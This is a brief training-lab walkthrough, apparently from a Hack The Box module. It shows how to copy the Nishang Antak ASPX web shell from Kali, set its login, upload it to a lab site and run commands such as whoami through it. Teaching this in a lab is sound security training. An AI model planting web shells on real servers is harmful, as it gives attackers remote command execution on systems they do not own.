# What to Do in This Section (4 Easy Steps)

1. **Copy the file in Kali:**
   Open terminal and run this command:
   `cp /usr/share/nishang/Antak-WebShell/antak.aspx ./upload.aspx`

2. **Add your login details:**
   Open the file using `nano upload.aspx`. Go to **Line 14**. Change `Disclaimer` and `ForLegitUseOnly` to your own username and password (like `htb-student` / `htb-student`). Save and close.

3. **Upload the file to the lab website:**
   Add `<target_ip> status.inlanefreight.local` to your `/etc/hosts` file. Open the website in your browser and upload `upload.aspx`.

4. **Open and test the shell:**
   Go to this link in your browser:
   `http://status.inlanefreight.local/files/upload.aspx`
   Log in with your username and password. A blue box will open. Type `whoami` or `dir` to see if it works.
